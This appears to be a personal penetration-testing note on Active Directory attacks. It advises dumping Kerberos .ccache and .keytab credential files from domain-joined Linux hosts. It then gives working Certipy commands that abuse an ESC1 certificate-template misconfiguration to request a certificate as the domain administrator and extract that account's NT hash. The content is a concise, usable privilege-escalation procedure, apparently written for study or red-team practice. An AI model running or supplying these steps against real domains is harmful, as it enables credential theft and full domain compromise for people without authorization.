---
tags:
  - active-directory
  - adcs
  - certipy
  - privilege-escalation
---
# AD CS - ESC1 Abuse with Certipy & Linux Loot

## Domain-Joined Linux Loot
If you land on a Linux host connected to the domain, look for and dump Kerberos credential files:
- `.ccache`
- `.keytab`

## AD CS & ESC1 Misconfiguration
**AD CS (Active Directory Certificate Services)** issues certificates inside a domain. In an **ESC1** misconfiguration, a certificate template allows the requester to specify a **SAN (Subject Alternative Name)**—letting a low-privileged user request a certificate impersonating an administrator.

### 1. Request a Certificate as Administrator
```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC1-Test -upn administrator@corp.local -dns dc.corp.local
```

### 2. Authenticate with the Certificate & Extract the NT Hash
```bash
certipy auth -pfx administrator_dc.pfx -dc-ip 172.16.126.128
```

## Related
- [[Key Ports and Protocols]]
- [[Pass-the-Hash (PtH)]]
- [[Kerberos - Authentication Flow (KDC, TGT, TGS)]]